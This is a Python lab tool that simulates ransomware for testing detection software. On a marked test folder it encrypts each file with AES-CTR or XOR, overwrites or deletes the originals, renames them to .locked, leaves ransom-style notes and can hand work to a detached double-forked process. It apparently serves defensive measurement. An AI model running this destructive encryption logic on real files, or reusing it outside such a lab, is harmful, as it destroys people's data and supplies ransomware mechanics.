#!/usr/bin/env python3
"""HARMLESS LAB RANSOMWARE SIMULATOR (test VM only, see labguard.py). Scrambles the lab files in one marked folder so
behaviour.py can be measured. Nothing leaves the VM, no real malware code, no network.
  ransom.py <lab folder> <log name> [--cipher aes|xor] [--style inplace|newfile] [--delay s] [--split n]
  aes: AES-256-CTR (python3-cryptography), 16-byte nonce at the front, one key kept in memory (memcatch can find it)
  xor: 16-byte repeating XOR key (weak: unlock.py can undo it from an original)
  inplace: overwrite the file then rename it to .locked     newfile: write <file>.locked then delete the original
  --split n: after n files a detached second process (double fork) takes half of the rest (tests LOCKDOWN)
"""
import os, sys, time, argparse
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import labguard

ap = argparse.ArgumentParser()
ap.add_argument("folder"); ap.add_argument("name")
ap.add_argument("--cipher", default="aes"); ap.add_argument("--style", default="inplace")
ap.add_argument("--delay", type=float, default=0.0); ap.add_argument("--split", type=int, default=0)
a = ap.parse_args()
labguard.require(a.folder); log = labguard.logger(a.name)

key = os.urandom(32)
if a.cipher == "aes":
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    sealer = Cipher(algorithms.AES(key), modes.ECB()).encryptor()      # long-lived context, as real ransomware keeps one
    def scramble(data):
        nonce = sealer.update(os.urandom(16))
        return nonce + Cipher(algorithms.AES(key), modes.CTR(nonce)).encryptor().update(data)
else:
    xk = key[:16]
    def scramble(data): return bytes(b ^ xk[i % 16] for i, b in enumerate(data))

files = []
for root, dirs, names in os.walk(a.folder):
    for n in sorted(names):
        if n.startswith(".unbrick-lab") or n.endswith(".locked") or n.startswith("README_DECRYPT"): continue
        files.append(os.path.join(root, n))
files.sort()
log("start", files=len(files), cipher=a.cipher, style=a.style, key=key.hex())

def work(todo):
    noted = set()
    for p in todo:
        try:
            with open(p, "rb") as f: data = f.read()
            enc = scramble(data)
            if a.style == "inplace":
                with open(p, "wb") as f: f.write(enc)
                os.rename(p, p + ".locked")
            else:
                with open(p + ".locked", "wb") as f: f.write(enc)
                os.remove(p)
            log("file", path=p)
            d = os.path.dirname(p)
            if d not in noted:
                noted.add(d)
                with open(os.path.join(d, "README_DECRYPT.txt"), "w") as f: f.write("LAB TEST NOTE - this is an Unbrick test, nothing is lost\n")
        except OSError as e:
            log("error", path=p, err=str(e))
        if a.delay: time.sleep(a.delay)

if a.split and len(files) > a.split:
    work(files[:a.split]); rest = files[a.split:]
    if os.fork() == 0:
        os.setsid()
        if os.fork() == 0:
            log("split-child"); work(rest[1::2]); log("done"); os._exit(0)
        os._exit(0)
    work(rest[0::2])
else:
    work(files)
log("done")
